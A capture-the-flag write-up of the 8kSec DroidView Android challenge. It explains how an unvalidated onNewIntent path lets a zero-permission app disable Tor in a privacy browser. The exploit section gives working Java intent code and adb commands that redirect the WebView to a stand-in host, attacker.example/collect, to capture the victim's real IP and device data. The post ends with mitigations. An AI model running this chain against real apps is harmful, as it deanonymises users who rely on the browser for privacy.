---
title: "DroidView — 8kSec (Ultimate Private Browsing Solution)"
published: 2026-08-05
description: "A full walkthrough of the 8kSec DroidView challenge: a Tor privacy browser undone by inconsistent intent validation — a security toggle checked on one path but not another lets a zero-permission app disable Tor, redirect the WebView, and deanonymise the victim."
image: "/img/certs/8ksec/droidview.jpg"
tags: [android, 8ksec, mobile-hacking-lab, intent-spoofing, exported-components, logic-flaw, webview, reverse-engineering]
category: "mobile"
draft: false
---

## The challenge

DroidView markets itself as a *private browsing solution* that routes everything through Tor. The target package is `com.eightksec.droidview`. The goal is to show that a malicious app, holding **nothing but `INTERNET`**, can silently turn the privacy off and then use the app against its own user — redirecting them to an attacker page and leaking their real identity.

The bug is one of my favourite kinds: the same action is validated on one entry path and completely trusted on another. Find the unguarded path and the whole privacy model falls over.

Tools: **jadx-gui** for the static review, **Android Studio** to build the attacker app, and **adb**.

## Reading the manifest in jadx-gui

Open the APK in **jadx-gui**. `MainActivity` is exported, and next to the normal browsing filters it registers two custom actions with **no permission protection**:

```xml
<activity android:name="com.eightksec.droidview.MainActivity" android:exported="true">
  <intent-filter>
    <action android:name="android.intent.action.VIEW"/>
    <category android:name="android.intent.category.BROWSABLE"/>
    <data android:scheme="http"/><data android:scheme="https"/>
  </intent-filter>
  <!-- no permission protection -->
  <intent-filter><action android:name="com.eightksec.droidview.LOAD_URL"/></intent-filter>
  <intent-filter><action android:name="com.eightksec.droidview.TOGGLE_SECURITY"/></intent-filter>
</activity>
<service android:name="com.eightksec.droidview.TokenService" android:exported="true">…</service>
```

So there is a `LOAD_URL` action (drive the browser) and a `TOGGLE_SECURITY` action (flip the Tor protection), both reachable by any app.

## The inconsistency

`TOGGLE_SECURITY` *does* have a validation check — but only on the path that receives it through a `BroadcastReceiver`. Following where the action is handled in jadx-gui, the exact same action, when delivered straight to the exported `MainActivity` (so it arrives via `onNewIntent()`), skips the validation entirely:

```java
// BroadcastReceiver path — validated
if (isAuthorized(intent)) { toggleSecurity(intent); }

// MainActivity.onNewIntent — the same action, no check
@Override protected void onNewIntent(Intent intent) {
    String action = intent.getAction();
    if ("com.eightksec.droidview.TOGGLE_SECURITY".equals(action)) {
        toggleSecurity(intent);               // <-- no isAuthorized() here
    } else if ("com.eightksec.droidview.LOAD_URL".equals(action)) {
        loadUrl(intent.getStringExtra("url")); // <-- loads any URL into the WebView
    }
}
```

That is the entire flaw: one action, two code paths, and only one of them remembered to check.

## The exploit chain

With that, a zero-permission app chains three moves:

1. **Disable Tor** — send `TOGGLE_SECURITY` directly to `MainActivity` (the unvalidated path). Protection goes off.
2. **Redirect the browser** — send `LOAD_URL` with an attacker URL. DroidView loads it in its own WebView, now over the **real** connection.
3. **Deanonymise** — the attacker page (together with what the exposed `TokenService` and device fingerprint leak) collects the **real IP**, a device fingerprint, and the list of installed apps, and sends them home.

```java
// attacker app — only INTERNET
Context ctx = this;
// 1) kill Tor via the unvalidated onNewIntent path
startActivity(new Intent("com.eightksec.droidview.TOGGLE_SECURITY")
    .setClassName("com.eightksec.droidview","com.eightksec.droidview.MainActivity")
    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
// 2) drive the WebView to our page over the now-clear connection
startActivity(new Intent("com.eightksec.droidview.LOAD_URL")
    .setClassName("com.eightksec.droidview","com.eightksec.droidview.MainActivity")
    .putExtra("url","https://attacker.example/collect")
    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
```

## Running it

Install DroidView and the attacker app, then fire the two intents (a button, or `adb shell am start` for testing):

```bash
adb install -r DroidView.apk
adb install -r attacker.apk
adb shell am start -n com.eightksec.droidview/.MainActivity -a com.eightksec.droidview.TOGGLE_SECURITY
adb shell am start -n com.eightksec.droidview/.MainActivity -a com.eightksec.droidview.LOAD_URL --es url https://attacker.example/collect
```

Tor is off, the victim is looking at our page over their real connection, and the request that reaches our server carries their true IP — the one thing the whole app existed to hide.

## Mitigations

- **Validate every entry path the same way.** `onNewIntent()`, the broadcast path, and any deep link must all run the same `isAuthorized()` check — an action that is sensitive on one path is sensitive on all of them.
- **Do not export privacy-critical actions.** `TOGGLE_SECURITY` and `LOAD_URL` should be non-exported or `signature`-permission-guarded.
- **Never let an external intent drive the WebView to an arbitrary URL**, and fail closed — if security state is uncertain, keep Tor on rather than off.
